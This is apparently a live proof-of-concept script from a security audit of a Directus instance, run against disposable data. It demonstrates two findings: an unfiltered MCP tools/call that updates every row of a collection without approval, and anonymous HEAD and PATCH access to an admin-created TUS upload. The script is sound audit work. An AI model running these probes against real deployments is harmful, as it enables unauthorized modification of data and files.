import assert from 'node:assert/strict';
import { grantPublicFilePolicy } from './public-file-policy.mjs';

const base = process.env.PUBLIC_URL ?? 'http://127.0.0.1:8055';
const email = process.env.ADMIN_EMAIL ?? 'admin@example.com';
const password = process.env.ADMIN_PASSWORD ?? 'live-test-password-123';

async function request(path, options = {}) {
  const response = await fetch(new URL(path, base), options);
  const text = await response.text();
  let body;
  try { body = text ? JSON.parse(text) : null; } catch { body = text; }
  return { response, body, text };
}

const login = await request('/auth/login', {
  method: 'POST',
  headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ email, password }),
});
assert.equal(login.response.status, 200, `Admin login failed: ${login.text}`);
const token = login.body?.data?.access_token;
assert.ok(token, 'Login response did not contain an access token');

const auth = { authorization: `Bearer ${token}`, 'content-type': 'application/json' };

console.log('LIVE: authenticated to the disposable Directus instance');

// Create a disposable collection and field for F-02.
const collectionName = 'security_audit_live_probe';
let created = await request('/collections', {
  method: 'POST',
  headers: auth,
  body: JSON.stringify({
    collection: collectionName,
    meta: { icon: 'bug_report', note: 'Disposable security audit test data' },
    schema: {},
  }),
});
assert.ok([200, 201].includes(created.response.status), `Collection creation failed: ${created.text}`);

const field = await request(`/fields/${collectionName}`, {
  method: 'POST',
  headers: auth,
  body: JSON.stringify({
    field: 'probe_value',
    type: 'string',
    schema: { data_type: 'character varying', max_length: 255 },
    meta: { interface: 'input' },
  }),
});
assert.ok([200, 201].includes(field.response.status), `Field creation failed: ${field.text}`);

const seed = await request(`/items/${collectionName}`, {
  method: 'POST',
  headers: auth,
  body: JSON.stringify([
    { probe_value: 'before-one' },
    { probe_value: 'before-two' },
  ]),
});
assert.ok([200, 201].includes(seed.response.status), `Seed creation failed: ${seed.text}`);

const seeded = await request(`/items/${collectionName}?fields=id,probe_value&limit=-1`, { headers: auth });
assert.equal(seeded.response.status, 200, `Could not read seed records: ${seed.text}`);
const before = seeded.body?.data ?? [];
assert.equal(before.length, 2, 'Expected exactly two disposable records before MCP call');

const settings = await request('/settings', {
  method: 'PATCH',
  headers: auth,
  body: JSON.stringify({ mcp_enabled: true }),
});
assert.ok([200, 204].includes(settings.response.status), `Could not enable MCP: ${settings.text}`);

// The registry's execute meta-tool routes to the items tool. This exercises the real
// MCP HTTP handler, ToolRegistry approval callback, ItemsService, and PostgreSQL.
const mcp = await request('/mcp?tool_mode=registry', {
  method: 'POST',
  headers: { ...auth, accept: 'application/json' },
  body: JSON.stringify({
    jsonrpc: '2.0',
    id: 1,
    method: 'tools/call',
    params: {
      name: 'execute',
      arguments: {
        name: 'items',
        input: {
          action: 'update',
          collection: collectionName,
          data: { probe_value: 'after-mcp-no-filter' },
        },
      },
    },
  }),
});
assert.equal(mcp.response.status, 200, `MCP HTTP request failed: ${mcp.text}`);
assert.ok(!mcp.body?.error, `MCP JSON-RPC error: ${mcp.text}`);
const mcpText = JSON.stringify(mcp.body);
assert.ok(!mcpText.includes('APPROVAL_REQUIRED'), `MCP tool call required approval: ${mcpText}`);

const after = await request(`/items/${collectionName}?fields=id,probe_value&limit=-1`, { headers: auth });
assert.equal(after.response.status, 200, `Could not read updated records: ${after.text}`);
const updated = after.body?.data ?? [];
assert.equal(updated.length, 2, 'Expected both disposable rows to remain');
assert.ok(updated.every((item) => item.probe_value === 'after-mcp-no-filter'),
  `Expected both rows to be updated by the unfiltered MCP call; got ${JSON.stringify(updated)}`);
console.log('F-02 LIVE-POSITIVE: a real MCP tools/call without keys/query changed both disposable PostgreSQL rows.');
console.log(`F-02 EVIDENCE: before=${JSON.stringify(before)} after=${JSON.stringify(updated)}`);

await grantPublicFilePolicy(request, auth);
console.log('F-03 CONTROL: Public policy has file read/update permission only.');

// Create a resumable upload authenticated as the admin user, then access the same
// in-progress upload without Authorization. Only disposable test data is used.
const b64 = (value) => Buffer.from(value).toString('base64');
const tusCreate = await fetch(new URL('/files/tus', base), {
  method: 'POST',
  headers: {
    ...auth,
    'Tus-Resumable': '1.0.0',
    'Upload-Length': '4',
    'Upload-Metadata': [
      `filename_download ${b64('security-audit-probe.txt')}`,
      `type ${b64('text/plain')}`,
      `title ${b64('security-audit-probe')}`,
    ].join(','),
  },
});
const tusBody = await tusCreate.text();
assert.equal(tusCreate.status, 201, `TUS upload creation failed: ${tusCreate.status} ${tusBody}`);
const location = tusCreate.headers.get('location');
assert.ok(location, 'TUS create response did not include Location');
const uploadUrl = new URL(location, base);

const anonymousHead = await fetch(uploadUrl, {
  method: 'HEAD',
  headers: { 'Tus-Resumable': '1.0.0' },
});
assert.equal(anonymousHead.status, 200,
  `Anonymous HEAD did not access the upload (expected 200; got ${anonymousHead.status})`);

const anonymousPatch = await fetch(uploadUrl, {
  method: 'PATCH',
  headers: {
    'Tus-Resumable': '1.0.0',
    'Upload-Offset': '0',
    'Content-Type': 'application/offset+octet-stream',
  },
  body: Buffer.from('LIVE'),
});
assert.equal(anonymousPatch.status, 204,
  `Anonymous PATCH did not modify the upload (expected 204; got ${anonymousPatch.status}): ${await anonymousPatch.text()}`);
assert.equal(anonymousPatch.headers.get('upload-offset'), '4',
  'Anonymous PATCH response did not advance the upload offset to 4');

const anonymousVerify = await fetch(uploadUrl, {
  method: 'HEAD',
  headers: { 'Tus-Resumable': '1.0.0' },
});
assert.equal(anonymousVerify.status, 200, 'Anonymous follow-up HEAD failed');
assert.equal(anonymousVerify.headers.get('upload-offset'), '4',
  `Expected anonymous write to advance offset to 4; got ${anonymousVerify.headers.get('upload-offset')}`);

console.log('F-03 LIVE-POSITIVE: anonymous HEAD and PATCH accessed an upload created with authenticated accountability.');
console.log('F-03 EVIDENCE: authenticated create=201; anonymous HEAD=200; anonymous PATCH=204; final offset=4.');
console.log('All runtime probes used a disposable PostgreSQL database and a disposable collection/upload.');
